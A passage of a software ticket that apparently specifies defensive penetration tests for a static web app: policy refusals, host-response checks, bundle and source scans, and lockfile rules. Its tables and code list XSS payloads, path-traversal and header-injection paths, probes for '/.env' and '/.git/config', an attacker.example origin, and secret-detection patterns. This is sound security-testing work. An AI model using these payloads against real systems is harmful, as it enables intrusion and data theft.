**A26.** No directive of the policy governs a top-level navigation: `navigate-to` was removed from the standard and no browser enforces it. The attack runs from the test's own code, and the row asserts what is seen, that one request for each address reaches the route, and writes the annotation `F1` on the test. The site cannot create such a navigation from typed text (rows I1 to I8 and N1 to N3), and its links come only from the register (ticket 19, row L1, and row I1's address check).

The guard reports problems for most of these on purpose. `pen-policy.spec.ts` sets `test.use({ autoCheck: false })` and ends each test with `expect(policyProblems(await guard.problems(), allowed, refusal)).toEqual([])`. A reported problem's code is the text before the first colon. Any code that is not in the row's `allowed` list is a problem, so `seed`, `request-body`, `request-method`, `request-query`, `storage-cookie`, `storage-local`, `storage-session`, `storage-indexeddb`, `storage-cache`, `storage-service-worker`, `history-state` and `page-error` are problems unless a row below allows them. The allowed codes for every refused run are `policy-violation`, `console` and `request-other-host` (Chromium raises a request for a blocked load). Added for single rows: `url` for A19, A25 and A26; `request-method` and `request-body` for A17 and A18, because the beacon and the form post are POST requests that carry a body, and Chromium raises a request event for them even when the policy blocks them; `websocket` for the control of A16. For a control run every row also allows `response-policy`, because the header was rewritten.

## The host checks

The pure checks are in `scripts/pen-host-checks.ts`. They build on `Fetched`, `documentProblems`, `assetProblems` and `notFoundProblems` of `scripts/deployed-checks.ts`, which stay as they are.

```ts
// scripts/pen-host-checks.ts
import type { Fetched } from './deployed-checks.ts'

export type Target = 'export' | 'live'
/** The eight odd paths of row H4, after `/no-such-page-pen-test`. */
export const ODD_PATHS: readonly string[] = [
  '/%00',
  '/%0d%0aSet-Cookie:%20pen=1',
  '/..%2f..%2fetc%2fpasswd',
  '/%2e%2e/%2e%2e/etc/passwd',
  '/<script>window.__pwn=1</script>',
  '//other.example/',
  '/' + 'a'.repeat(3000),
  '/?q=<script>window.__pwn=1</script>',
]
/** The paths of row H5. The source map path of the first script is added when the test runs. */
export const SENSITIVE_PATHS: readonly string[] = [
  '/.git/config', '/.env', '/package.json', '/src/main.tsx', '/.vercel/project.json', '/README.md', '/.DS_Store',
]
export const MAX_LIVE_REQUESTS = 40
export const LIVE_GAP_MS = 300

/** Problems every response must avoid, whatever its status: a cookie, an `x-powered-by` header, a `server` header
 *  with a digit in it, an `access-control-allow-credentials` header. */
export function commonProblems(res: Fetched): string[]
/** An HTML response with status 200 or 404 must carry the policy and the referrer policy exactly. */
export function policyHeaderProblems(res: Fetched): string[]
/** Row H4: status below 500, no `location` to another origin, the raw `<script>` text not in the body, `commonProblems`,
 *  and `policyHeaderProblems` when the status is 200 or 404. */
export function oddPathProblems(path: string, res: Fetched, origin: string): string[]
/** Row H5: status 404, and none of the markers `[core]`, `"name":`, `import `, `PRIVATE KEY`, `sourceMappingURL`,
 *  `lockfileVersion` in the body. */
export function sensitivePathProblems(path: string, res: Fetched): string[]
/** Row H6: status 404, or status 200 with a body equal, after trimming, to `committed`. */
export function vercelJsonProblems(res: Fetched, committed: string): string[]
/** Row H7: status 404, or a redirect with a same-origin `location`; never a 200 that names an asset file or says `Index of`. */
export function listingProblems(res: Fetched, origin: string, assetNames: string[]): string[]
// `assetNames` is the result of `readdirSync('out/assets')`.
/** Row H8: the cross-origin answer to an OPTIONS request that sent `Origin: https://attacker.example`. A problem when
 *  `access-control-allow-credentials` is present, or when `access-control-allow-origin` is `https://attacker.example`
 *  (the host reflects the caller). A value of `*` is not a problem: the host sets it for static files, and the value seen
 *  is written to the Evidence section. */
export function corsProblems(res: Fetched): string[]
/** Row H11, live: the document's `cache-control` holds `max-age=0`, `no-cache`, `no-store` or `must-revalidate`, and
 *  holds neither `immutable` nor `s-maxage=` with a number above 0. */
export function documentCacheProblems(res: Fetched): string[]
/** Row H12, live: status 301, 302, 307 or 308 and a `location` that starts with the https origin. */
export function httpRedirectProblems(res: Fetched, httpsOrigin: string): string[]
/** Row H13, live: `strict-transport-security` with `max-age` of at least 31536000. */
export function hstsProblems(res: Fetched): string[]
export type TlsFacts = { protocol: string | null; authorized: boolean; validToMs: number; names: string[] }
/** Row H13, live: protocol TLSv1.2 or TLSv1.3, authorized, valid for at least 7 more days, and `names` holds the host
 *  or a wildcard that covers it. */
export function tlsProblems(facts: TlsFacts, host: string, nowMs: number): string[]
/** Row H14, live: status 401 or 403, or a redirect whose `location` host is `vercel.com`; and a body that holds
 *  neither the demonstration line nor `build-commit`. A cookie is allowed here, because the host sets its sign-in one. */
export function deploymentProblems(res: Fetched): string[]
```

`e2e/pen-host.spec.ts` imports these, reads `out/index.html` with `node:fs`, and sends each request with Node's `fetch` (`redirect: 'manual'`, `credentials: 'omit'`) through one helper, `sendOnce(path, init)`. That helper adds 1 to a counter and throws when the counter passes `MAX_LIVE_REQUESTS` on the live target, waits `LIVE_GAP_MS` before each live request, and appends the method and address to the list written to `artifacts/pen-test/host-requests-<target>.json` after the last test. The file sets `test.describe.configure({ mode: 'serial' })`, runs only in the `chromium` project (`test.skip(browserName !== 'chromium')`) so the live address is asked once, and calls `a11y.notApplicable('the host rows read no screen')` in a `beforeEach`. `target` is `export` when `PRIVACY_AUDIT_URL` is not set and `live` otherwise. Rows H11, H13 (the header), H9, H10 and H16 read responses that rows H1 to H8 and H12 already fetched and send nothing new. The live run sends H1 (1), H2 (2), H3 (1), H4 (8), H5 (8), H6 (1), H7 (2), H8 (3), H12 (1), H14 (3) and H15 (2) requests, 32 in all, and the TLS check opens one connection that is not a request. On the export the server is `scripts/serve-out.ts`, which answers every request with `Cache-Control: no-store` and hides `vercel.json`, so rows H11 to H16 are skipped there with the reason stated.

## Checks of the built folder, the source and the lockfile

```ts
// scripts/export-checks.ts, added
/** Every file of the export that is not on the list: index.html, 404.html, vercel.json, and under assets/ one file
 *  ending .js or .css. Paths are relative to out/, with forward slashes. */
export function exportFileProblems(files: string[]): string[]
/** A built .js, .css or .html text that holds a source map reference (`sourceMappingURL`), a local path
 *  (`/Users/`, `/home/`, `/private/`, `/var/folders`, `C:\`, `node_modules`, `.scratch`, `MyNewAgent`, `docs/agents`),
 *  an email address (`[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}`), a secret shape (an AWS key `AKIA` and 16 capitals or digits, `-----BEGIN ` and `PRIVATE KEY`,
 *  `sk-` and 20 letters or digits, `ghp_`, `gho_`, `ghu_`, `ghs_` or `ghr_` and 20 letters or digits, `xox` and one of
 *  `b a p r s` and a dash, a JSON web token `eyJ` and 10 characters and a dot), a local host (`localhost`,
 *  `127.0.0.1`), `process.env`, `import.meta.env`, or in a .js file `eval(`, `new Function(` or `document.write(`. */
export function bundleProblems(file: string, text: string): string[]
/** Every `a` whose href starts https:// or http:// must have target="_blank", rel="noopener noreferrer" and
 *  referrerpolicy="no-referrer". An `a` with a root-relative href is not held to it. */
export function anchorProblems(file: string, html: string): string[]
```

A pattern of `bundleProblems` that fires on a real build where the matched text is not a secret, a path or a real address is not weakened here: the ticket stops and the owner decides, as for any other guard change. `check-export.ts` calls `exportFileProblems(files)` with the list it already builds, made relative to `out/` with forward slashes, `bundleProblems` for every file that ends `.js`, `.css` or `.html`, and `anchorProblems` for every `.html` file. A problem names the file and the rule and never prints the matched text.

What the source check holds today, read on 2026-12-01: ban B29 of `scripts/source-bans.ts` holds `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `dangerouslySetInnerHTML`, `srcdoc`, `srcDoc`, `document.write` and `document.writeln`; ban B20 of Oxlint holds `eval`; and Oxlint's `no-implied-eval` holds `new Function`, `Function(` and a string given to `setTimeout` or `setInterval`, which a scratch run against this repository's lint settings confirmed. Nothing held markup built by hand with `createElement` for tags other than the few B31 names, markup parsing, `setAttribute`, or cross-window messages. Those are the missing forms, and the one rule below adds them. The forms Oxlint already holds get planted rows in `planted-violations.test.ts` and no new rule.

Source scan, in `scripts/source-bans.ts`: one rule is added to `RULES`, after `B46`.

```ts
{
  id: 'B47',
  patterns: [
    /\b(createElementNS?|createContextualFragment|DOMParser|parseFromString|setHTML|setHTMLUnsafe|parseHTMLUnsafe|XSLTProcessor|importNode|adoptNode|postMessage|MessageChannel|onmessage)\b/,
    /\.(setAttribute|setAttributeNS|setAttributeNode|insertAdjacentElement|appendChild|replaceChild|insertBefore|replaceWith|prepend|append|cloneNode)\s*\(/,
    /\baddEventListener\(\s*["']message["']/,
  ],
  kinds: CODE,
},
```

It forbids building or parsing markup by hand and cross-window messages anywhere under `src/`, because React is the only thing that writes to the page. On 2026-12-01 the pattern has no hit in `src/`.

`scripts/supply-chain.test.ts` reads `package.json`, `pnpm-lock.yaml` and `git ls-files`, with no network and no YAML library. It holds and exports one function, `supplyChainProblems(pkg: unknown, lockText: string, tracked: string[]): string[]`, which returns one string for each fault, naming the rule (`D2` to `D6`) and the package name or file, never a value. It reads the lock text line by line:

- D2: `pkg.scripts` holds a key `preinstall`, `install`, `postinstall` or `prepare`.
- D3: a line whose trimmed text starts `resolution:` does not hold `integrity: sha512-`.
- D4: a line whose trimmed text starts `resolution:` holds `tarball:`, `repo:` or `directory:`.
- D5: a line holds `requiresBuild: true`, or a path of `tracked` ends `.npmrc`.
- D6: the lines between a line that is exactly `    dependencies:` or `    devDependencies:` (four spaces) and the next line with four or fewer leading spaces are read as pairs: a name at six spaces (the quotes of `'@scope/name':` removed) and a `specifier:` value at eight spaces. The value must equal the text of the same name in `pkg.dependencies` or `pkg.devDependencies`, must not start with `^` or `~`, and every name of those two objects must have a pair. The `packageManagerDependencies` block is a different key and is not read. The lock file holds two documents, each with `importers:` and `packages:`, and the line scans cover both.

## Findings: severity and what happens

| Severity | Meaning | What is done |
|---|---|---|
| Blocker | A script runs, a typed value leaves the page or is kept, a directive does not refuse its attack, a secret or a source map is in the built files, a high or critical advisory on `react` or `react-dom` | The ticket stops. The owner is told first |
| High | A defect that exposes a person's work only with another fault, a policy directive that is missing for a path the site has | Fixed in `src/` or `scripts/` here, by the smallest change, with the commit named. A change to the policy, a guard check, an allowlist entry or a frozen contract goes to the owner |
| Medium | A check or control that can pass with nothing to find; a host answer that differs from the stated rule | Fixed here the same way |
| Low | A hardening gap with no known path to harm | Recorded with the reason, and the owner decides in the Questions below |
| Info | A fact about the platform or the browsers that cannot be changed from this repository | Recorded with the reason |

## Running

| Target | Command, from the repository root | Notes |
|---|---|---|
| The built export | `vp run build`, then `node node_modules/@playwright/test/cli.js test --project=chromium --project=webkit e2e/pen-injection.spec.ts e2e/pen-policy.spec.ts e2e/pen-host.spec.ts`, with `PRIVACY_AUDIT_URL` not set | The same files also run inside `vp run check`, with every other suite. The unit rows run in `vp test run` |
| The demonstration address | `vp run pentest:live` | Only on the owner's word in the session. `scripts/pen-live.ts` imports `liveAuditProblems` from `scripts/audit-live-checks.ts`, prints each reason as `pen-live: <reason>` and exits 1 when the list is not empty, and otherwise runs `node node_modules/@playwright/test/cli.js test --project=chromium --project=webkit e2e/pen-policy.spec.ts e2e/pen-host.spec.ts` with the caller's environment and `PRIVACY_AUDIT_URL` set to `siteUrl`. It writes nothing else. Run from the clean clone of the commit the address serves, so `out/` is the deployed build |
| The audit | `vp pm config get registry`, then `vp pm audit` and `vp pm audit --production` | Only on the owner's word. See rows D7 to D9 |

On the live address `pen-policy.spec.ts` runs four tests for each browser, each with one page load of the site: A27a runs the attacks A1 to A18 and A20 to A24 in turn on one page, A27b runs A19, A27c runs A25 and A27d runs A26. Its refused runs are the only rows it runs there; N1 to N5 and every control are skipped with `test.skip(target === 'live', ...)`.

## The tier 3 review

The reviewer is an agent that built none of this ticket and reads the whole tracked tree at the commit that closes it, in a separate session. The reviewer does four things and writes each into Comments with its outcome.

1. Repeats by hand, from the commands in this ticket and not from the tests, these rows on the export: I1 with P02 and P08, I3, I9, A1, A5, A18, A20, A25, H3, H5 and B3. A row that the reviewer cannot repeat is a finding.
2. Plants one fault for each control and shows it fails: the policy header removed (A1 to A25 controls and N1 to N3), one directive loosened at a time, a `.map` file and a `.env` file added to a copy of `out/` (B1), and a markup string typed into the page by script (N4).
3. Adds at least three attacks of their own that are not in the lists above, one for typed text, one for the policy and one for the host, runs them and records the result.
4. Reads rule 1 to rule 6 of the Rules of engagement against the diff and the host's request list file, and checks that no live request is outside the list.

Repository text goes to no other vendor's command line unless the owner says so in the conversation where it happens. The owner signs the ticket off.

## I/O and edge cases

The outline's rows E1, E2 and E3 are replaced by I1 (a script in a label), A25 (framing) and H3 (a missing path), which are stricter. Figures here are literals of the code or counts read from it. This ticket adds no word a person reads and no figure to a sheet or a screen, so no PRD figure is involved. A "view" is a screen or sheet in the Shown column of The typed fields. The browsers are Chromium and WebKit unless a row says Chromium only (the PDF).

| Row | Input or state | Expected outcome |
|---|---|---|
| I1 | For each of P01 to P29: open Enter, type the balances `100` and `20` with `Available`, `fitTo(payload, 20)` in `Time I counted it (optional)`, add a cost with `fitTo(payload, 60)` in `What it is`, amount `5`, `Cash only`, the option `Day 1, Tue Dec 1`. Review. Then open the money picture, `My week sheet` and `Preview and print`, and `Copy by hand instead` | Every view returns an empty `checkView`. `__pwn` is not set. The guard reports nothing. Each ASCII payload is in the text of the picture, the preview and the copy text as typed. The value passed to `checkView` is the text as the box keeps it: `fitTo(payload, 20)` for the time and the whole payload for the label. `history.state` is `{ app, screen, load }`. 29 tests for each browser |
| I2 | I1 for P01, P02, P08, P12 and P23, in Chromium, with `page.emulateMedia({ media: 'print' })` on the preview, and `page.pdf({ format: 'Letter', preferCSSPageSize: true })` | `domProblems` is empty in print media. `pdfPageTexts` and `squash` of `e2e/support/pdf-text.ts` give a text that holds the squashed label and the squashed time. The pages written are under `artifacts/pen-test/` |
| I3 | CORE payloads in T3: the steps of ticket 17 row J1 up to the wording box, with the payload in `My request, in my own words`, then `Print my request` and the preview | The textarea holds the payload cut to 600 characters and 12 lines. The request sheet preview holds each ASCII line as text. Every view clean. No request, no storage. The PDF of the request sheet holds the text (Chromium) |
| I4 | CORE payloads in T4: the steps of ticket 19 row J1 up to the wording box, with the payload in `What I will say or write`, then `Print questions and terms` | As I3 for the card-bill request sheet |
| I5 | CORE payloads in T5: the steps of ticket 20 row B16, with the payload in `My question for my card company`, then `Print these questions` | The textarea holds at most 200 characters. The guide sheet holds the payload with every run of white space collapsed to one space. Every view clean |
| I6 | CORE payloads in T6: the steps of ticket 22 row Z22, with `fitTo(payload, 200)` in `Note (optional)`, then on `My week sheet` `Action summaries (what I wrote down on Record what happened)`, `Record 1: Somewhere else, Find my state's agency` and `Note for record 1` ticked, then `Preview and print`, then `Copy by hand instead` | The preview holds the note as text. The copy text does not hold it. Every view clean |
| I7 | CORE payloads in T7: the session of I1 with the payload as the cost label (a one-day cost on Day 1) and the time `9am`, then the steps of T7 with Cash `90`, `Money on my release card` `10`, `Available`, and `fitTo(payload, 20)` in the time box. The first `checkView` runs on the `Update from today` screen before the last step | The `Update from today` screen holds the label as text in the paid list. After `Update my money picture` the picture's line `Counted on Day 1, Tue Dec 1, <time>` holds the cut payload as text. Every view clean |
| I8 | CORE payloads in T8: the steps of the Seeds section of ticket 27 (row Z27), with `fitTo(payload, 60)` in place of each of the two label seeds `SEED-LABEL-ZM3` and `SEED-LABEL-ZN8`, then `Rebuild my figures` and `Show my money picture` | The rebuilt picture holds the label as text. Every view clean |
| I9 | Each of P01 to P29 typed whole into the Cash box, then `Review my money picture` | An error shows beside the box, the summary matches `/^\d+ things? to fix\. Nothing was saved yet\.$/`, focus is on the box, and `document.body.textContent` holds none of the typed text (the box's value is not text content). The message is `Enter an amount in dollars, such as 12 or 12.50.` Every amount box of every screen is the one `MoneyField` part (`src/ui/parts/money-field.tsx`), so the Cash box stands for them all |
| I10 | Choose `A date after the plan ends` for a cost, then set the `Date` box's `value` to `<script>window.__pwn=1</script>` with `page.evaluate` | The box holds the empty string, because the browser's date input refuses the text. Review shows the required-date error and nothing from the string |
| I11 | `LONG_TEXT` filled into `What it is`, then into the time box; `LONG_LINES` and `LONG_TEXT` into each of the three text areas; `LONG_DIGITS` into the Cash box. The viewport is 360 by 740 | Each action ends within 5 seconds. The label box shows `Keep this to 60 characters or fewer.`, the time box `Keep the time to 20 characters or fewer.`, the Cash box `Enter an amount up to $999,999.99.`. A text area holds at most its characters and 12 lines. No message holds the typed text. `document.documentElement.scrollWidth` is at most `innerWidth` |
| I12 | The label `__proto__` on one cost and `constructor` on another, both with amount `5`, then every view of I1 | Both costs are listed with their own amounts. `sentinelProblems` is empty, so `Object.prototype` has no key |
| I13 | CORE payloads as the label, then `armTitleThrow` copied from `e2e/start.spec.ts` and `About and limits` pressed | The heading `Something went wrong on this screen` has focus. The text `Your work is still in this tab.` shows. The `My return values` block holds the label as text. `domProblems` is empty. The guard reports no console message |
| I14 | P01, P02 and P08 inserted with `page.keyboard.insertText` (the path a paste or an input method takes) into `What it is`, the time box and `My request, in my own words`, then the views of I1 and I3 | Every view is clean, as in I1 and I3. The typed value is the same as with `fill` |
| I15 | The labels P22, P23, P24 and P25 on a typed session (not an example), every view of T1 and T2 | No element that matches a forbidden selector holds the text. The strip reads `<name> · <title>` with no `FICTIONAL`. `[data-sheet-footer]` holds only the site address, `Print date: <date>`, the source versions and the self-prepared line |
| I16 | The same four values: write the positions | `artifacts/pen-test/typed-positions.json` exists and is an object keyed by payload id (`P22` to `P25`), whose values are objects keyed by view name (the `name` of the view of `PLACES`, for T1 and T2), whose values are the array that `positionsOf` returned, written with `JSON.stringify(object, null, 2)`. The test passes whatever the list holds. The owner reads it for question 1 |
| I17 | Each of P01 to P29 typed into the ZIP box with `page.keyboard.type`, and again with `page.keyboard.insertText`, then `Show the ways to apply` | The box keeps only the digits of the payload: its `value` is digits only. `document.body.textContent` holds the payload nowhere as a whole string (the page's own words hold letters and marks, so no single character is tested). With fewer than 5 digits the error `Enter the 5 digits of your ZIP code.` shows beside the box and `aria-invalid` is `true`. With 5 digits the card, the notice or the unknown-ZIP notice of ticket 40 shows and none of them holds the typed payload as a string, only its digits in the ZIP chip and the notice heading. `domProblems` is empty, `__pwn` is not set and the guard reports nothing. The digits are in no address, `history.state`, title, storage or request. 29 tests for each browser |
| N1 | The header removed with `withPolicy(page, null)`, then I1 for P01 | `__pwn` is not set. `domProblems` is empty. The first layer holds with no policy. Export only |
| N2 | The same for P02 | As N1 |
| N3 | The same for P03 and P10 | As N1 |
| N4 | With the real policy, `page.evaluate` runs `document.body.insertAdjacentHTML('beforeend', '<img src=x onerror=window.__pwn=1>')` | `domProblems` reports a forbidden `img` and an attribute `onerror`. The guard reports `policy-violation: script-src-attr`. `__pwn` is not set, because the policy refused the handler. So the instruments of this ticket see markup when it exists |
| N5 | `page.goto('/?q=<script>window.__pwn=1</script>#<img src=x onerror=window.__pwn=1>')` | The Start heading shows. `document.title` is the Start title. `domProblems` is empty. `__pwn` is not set. The only problem codes the guard reports are `url` and `request-query`, because the address has a query. Export only |
| A1 to A24 | For each attack of the table: the real policy, then the control for each directive in `directives` | Real policy: the outcome has a violation that matches `refusal` and `effect` is false. Control: `effect` is true, and no violation of that directive. Chromium and WebKit. The controls of A3, A8 and A24 run in Chromium only, because WebKit's blob and prefetch behaviour was not read. A16, A23 and A24 assert only the violation on the real policy and its absence in the control. A8 in WebKit asserts that no violation and no request happen, with the policy and without it |
| A25 | Framing by `http://attacker.example/`, real policy, then the control | Real policy: the frame does not show `What do you need today?` and a console message holds `frame-ancestors`. Control: it shows that text |
| A26 | `location.assign('https://other.example/n')`, then a `meta` refresh | A request for each address reaches the route. The test carries the annotation `F1`. No violation |
| A27 | On the demonstration address, four tests: A27a runs A1 to A18 and A20 to A24 on one page load, A27b runs A19, A27c runs A25, A27d runs A26 | Every refused run passes as on the export, with `<o>` the address in `siteUrl`. No control runs |
| H1 | `GET /` | `documentProblems` is empty with the commit read from `out/index.html`; `policyHeaderProblems` and `commonProblems` are empty. The policy equals `CONTENT_SECURITY_POLICY` and the referrer policy `no-referrer`, byte for byte |
| H2 | `GET` of each first-load asset of `firstLoadAssets` | `assetProblems` and `commonProblems` are empty. The content type starts with `text/javascript` or `application/javascript` for the script and `text/css` for the stylesheet |
| H3 | `GET /no-such-page-pen-test` | `notFoundProblems` and `commonProblems` are empty. The body does not hold the path |
| H4 | `GET` of each of the eight `ODD_PATHS` | `oddPathProblems` is empty for each. The path with `Set-Cookie` in it sets no cookie, and the path `//other.example/` does not redirect to another host |
| H5 | `GET` of each of `SENSITIVE_PATHS` and of the first script's address with `.map` added | `sensitivePathProblems` is empty for each: status 404, and no file content |
| H6 | `GET /vercel.json` | `vercelJsonProblems` is empty against `public/vercel.json`. On the export the status is 404. A 200 on the live address is recorded as finding F6 |
| H7 | `GET /assets/` and `GET /assets` | `listingProblems` is empty for each |
| H8 | `HEAD /`; `OPTIONS /` with the header `Origin: https://attacker.example`; `POST /` with an empty body | HEAD returns the status of GET and the same policy. `corsProblems` is empty. The POST status is below 500, with no cookie, and the policy header when the status is 200 or 404 |
| H9 | Every response of rows H1 to H8 | None has a `set-cookie` header, except those of H14 |
| H10 | Every response of rows H1 to H8 | None has `x-powered-by`. A `server` header, when present, has no digit. The value seen is written to the Evidence section |
| H11 | Live: the document's `cache-control` | `documentCacheProblems` is empty. The document holds no typed data, because typed data exists only in memory, so `no-store` is not required |
| H12 | Live: `GET http://<host>/` with `redirect: 'manual'` | `httpRedirectProblems` is empty: a redirect to the https address of `siteUrl` |
| H13 | Live: the `strict-transport-security` header of `/`, and one `node:tls` connection to port 443 with the host as server name | `hstsProblems` and `tlsProblems` are empty. The protocol, the days left on the certificate and whether `includeSubDomains` and `preload` are present are written to the Evidence section |
| H14 | Live: the last three distinct `deployment` addresses of `artifacts/deploy-log.jsonl` | `deploymentProblems` is empty for each: the host asks for a sign-in and shows none of the page. The `deployment` value of each log line is the JSON text the deploy command printed, and the address is its `deployment.url`. A log with no usable line fails the row and names the file. The Evidence section records the status for each and never the address or the account name, because the repository is public |
| H15 | Live: `GET /_vercel/insights/script.js` and `GET /_vercel/speed-insights/script.js` | Status 404 each, with no cookie |
| H16 | Live: the response bodies already read for rows H1 and H2 (no new request), each as text, against `readFileSync` of `out/index.html` and of the two first-load assets, read as `utf8`, and the `build-commit` meta of `/` | All equal. When they differ the run stops, and Comments says which commit the address serves. The owner decides on a deploy, which is a separate word |
| U1 to U12 | `scripts/pen-host-checks.test.ts`: for each function of The host checks, one response that passes and one that fails | The function returns no problem for the first and at least one for the second. `tlsProblems` fails on `TLSv1.1`, on `authorized: false` and on a certificate with 6 days left |
| B1 | `exportFileProblems(['index.html', '404.html', 'vercel.json', 'assets/a.js', 'assets/a.css'])`, and with `assets/a.js.map`, `.env`, `.DS_Store`, `notes.txt` added one at a time | No problem for the first. A problem for each added file |
| B2 | `bundleProblems('a.js', '//# sourceMappingURL=a.js.map')` | A problem |
| B3 | A text holding `/Users/` and a name; one holding `node_modules/react`; one holding `C:\work` | A problem each. The problem names the file and the rule, never the matched text |
| B4 | A text holding `someone@example.com`; one holding `a@b` | A problem for the first and none for the second |
| B5 | A text holding `AKIA` and 16 capitals; one holding `-----BEGIN PRIVATE KEY-----`; one holding `eyJhbGciOiJIUzI1NiJ9.x` | A problem each |
| B6 | A text holding `localhost`; one holding `127.0.0.1`; one holding `process.env.X` | A problem each |
| B7 | A `.js` text holding `eval(1)`, `new Function('x')` and `document.write('x')`; the same text in a `.css` file | A problem for each in the `.js` file. None in the `.css` file |
| B8 | `anchorProblems` of `<a href="https://x.example/">y</a>`, of the same with the three attributes, and of `<a href="/">y</a>` | A problem for the first. None for the other two |
| B9 | `node scripts/check-export.ts` on the built `out/` | Exit 0. Today `out/` holds `index.html`, `404.html`, `vercel.json` and two files under `assets/`, no source map, no match for B2 to B7, and no address but the register's links, `siteUrl`, the `www.w3.org` namespaces and `https://react.dev/errors/` |
| S1 | `source-bans.ts` against the forms `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `dangerouslySetInnerHTML`, `srcdoc`, `document.write`, `document.writeln` | Ban B29 reports each. The existing rows B29 of `source-bans.test.ts` pass with no edit |
| S2 | `vp lint` on a planted `new Function('return 1')` and on a planted `setTimeout('window.x = 1', 10)` | Oxlint reports `no-implied-eval` for each, and on the planted `(0, eval)('1')` reports `no-eval` and `no-restricted-globals`. Two rows are added to `planted-violations.test.ts` for the first two. They pass on 2026-12-01 against the config as it is |
| S3 | `findBans` of each planted text: `document.createElement('video')`, `new DOMParser()`, `range.createContextualFragment(x)`, `el.setAttribute('onclick', x)`, `parent.appendChild(x)`, `window.postMessage(x)`, `addEventListener('message', f)` | B47 reports each, once |
| S4 | `findBans` of `const appendix = 1`, `replaceWithStart(id)`, `'Please append a note'` and `const parser = 1` | No B47 hit |
| S5 | The real `src/` tree | No B47 hit and no hit of any other ban. The existing sweep test of `source-bans.test.ts` covers it |
| S6 | `testFileProblems('e2e/pen-policy.spec.ts', 'test.use({ autoCheck: false })')` and the same text for `e2e/pen-injection.spec.ts` | No problem for the first, a T2 problem for the second |
| D1 | `supplyChainProblems` of the real files | Empty |
| D2 | A `package.json` with a `postinstall` script; with `prepare`; with `preinstall` | A problem each |
| D3 | A lock text with one `resolution:` line that has no `integrity: sha512-` | A problem |
| D4 | A lock text with `tarball:`, `repo:` or `directory:` in a resolution | A problem each |
| D5 | A lock text with `requiresBuild: true`; a tracked `.npmrc` | A problem each |
| D6 | A direct dependency whose lock `specifier` differs from its `package.json` text, or has a `^` or `~` | A problem |
| D7 | `vp pm config get registry`, on the owner's word | Prints `https://registry.npmjs.org/`. Any other value stops the step. `git ls-files` shows no `.npmrc`. The audit sends the package names and versions of `pnpm-lock.yaml`, which is a public file, to the registry. It sends no source text, no typed value and no credential |
| D8 | `vp pm audit --production`, on the owner's word | The output is pasted into Evidence. A high or critical advisory on `react` or `react-dom` is a blocker. A lower one is a Medium or Low finding. A fix is a version change, which needs the owner's word |
| D9 | `vp pm audit`, on the owner's word | The output is pasted into Evidence. An advisory on a development dependency is recorded as Low at most, because it is not shipped. If the command fails because the registry answers with an error, the Evidence section says `not run` with the error text, the ticket stops, and the owner chooses |
| X1 | `git diff --name-only <the commit this ticket started from>` | Only files in Target files, plus `src/**` files named in the Evidence section |
| X2 | `vp run check` | Passes: lint, unit suites (including `no-model-sdk`, which is unedited), the build, the export checks, Chromium and WebKit with the three new e2e files |
| X3 | `git diff <start> -- package.json` | The one added line `pentest:live`. The `check` script and the dependencies are unchanged |
| X4 | `vp run check` and a grep of the files it runs for `PRIVACY_AUDIT_URL` | The variable is never set by `check`. No live row runs inside it |
| X5 | `scripts/audit-live-checks.test.ts` row L7 | Edited so it expects exactly `privacy-audit.spec.ts`, `pen-policy.spec.ts` and `pen-host.spec.ts`, and no other file. L5 and L6 are unchanged |
| X6 | `artifacts/pen-test/host-requests-live.json` after the live run | At most 40 entries, each a GET, HEAD, OPTIONS or the one POST, in the order sent. The Playwright list output of the live run shows exactly the four tests A27a to A27d for each browser, and the host rows once |
| X7 | This ticket changes no sheet, no screen, no field, no word a person reads, and no page cap | No keyboard row, no 360 pixel row for a new screen and no error-field row applies. Dana's filled week sheet keeps its cap of 4 pages, and every other sheet keeps the cap its own ticket set |

Rows I1 to I16 and N1 to N5 are tests in `e2e/pen-injection.spec.ts` (I) and `e2e/pen-policy.spec.ts` (N and A). Rows H1 to H16 are tests in `e2e/pen-host.spec.ts`. U1 to U12 are in `scripts/pen-host-checks.test.ts`, B1 to B8 in `scripts/export-checks.test.ts`, S3 to S6 in `scripts/source-bans.test.ts`, S2 in `scripts/planted-violations.test.ts`, D1 to D6 in `scripts/supply-chain.test.ts`. B9, S1, S5, D7 to D9, X1 to X7 are read from a command. The Done note lists the rows each file covers. The injection tests set a limit of 90 seconds each.

## Readings

The spec, the PRD, `DESIGN.md` and the owner's decisions do not settle these. The ticket is built on each default, and the owner can confirm or change it.

| # | Reading | Default taken |
|---|---|---|
| 1 | Where the tests that plant violations live | In `e2e/pen-policy.spec.ts`, which turns the guard's automatic check off as `privacy-guard.spec.ts` does. Rule T2 of `scripts/source-bans.ts` names the two files that may write `autoCheck`, so that list gains this one file, with row S6. No guard check is weakened. The guard's own checks and its list of seeds are not edited |
| 2 | What proves a policy refusal | The page's `securitypolicyviolation` event as the guard prints it, together with no effect and, in Chromium, the end `net::ERR_BLOCKED_BY_CSP`. A request event alone is not proof, because Chromium raises one for a blocked load |
| 3 | Controls on the demonstration address | None. The header cannot be rewritten there, and row H1 compares its bytes with the policy that the export controls were run against |
| 4 | Navigation to another host | Not refused by any directive. Recorded as finding F1 (Info). The defence is that typed text can never create a navigation, which rows I1 to I8, N1 to N3 and the `registerAddresses` check show |
| 5 | A `<meta>` copy of the policy as a fallback | Not added. A `<meta>` policy cannot carry `frame-ancestors`, `scripts/export-checks.ts` forbids `<meta http-equiv>`, and `check-deployed` and the deploy script already stop a deploy that lacks the header. Rows N1 to N3 show the first layer holds with the header removed. Recorded as finding F2 (Low). Question 3 |
| 6 | Other response headers | `public/vercel.json` is not changed. Rows H2 and H1 record that `X-Content-Type-Options`, `Permissions-Policy` and `Cross-Origin-Opener-Policy` are absent, as finding F3 (Low). Question 2 |
| 7 | Typed text on paper | No new word. The positions are recorded and the owner answers question 1. Finding F4 (Low) |
| 8 | The payload list | The 29 texts above, the five-payload `CORE` for every field after Enter, and the full list for the two Enter fields and the amount boxes. This keeps the added test time small. A payload cut by a field's limit is still sent, because the cut text is what a person could type |
| 9 | Injection rows on the demonstration address | Not run there. The address serves the files of `out/` byte for byte (row H16), and typing in a browser sends nothing to the host |
| 10 | The audit command | `vp pm audit` and `vp pm audit --production`, on the owner's word, outside `vp run check`. They send the names and versions of the packages in the public lockfile and nothing else. No audit service is added and no dependency is added. The offline reading of the lockfile (D1 to D6) runs in `vp run check` and judges file hygiene only, not advisories |
| 11 | Caching | `no-store` is not required, because the document and the assets hold nothing typed. The rows ask only that the document can be revalidated after a deploy |
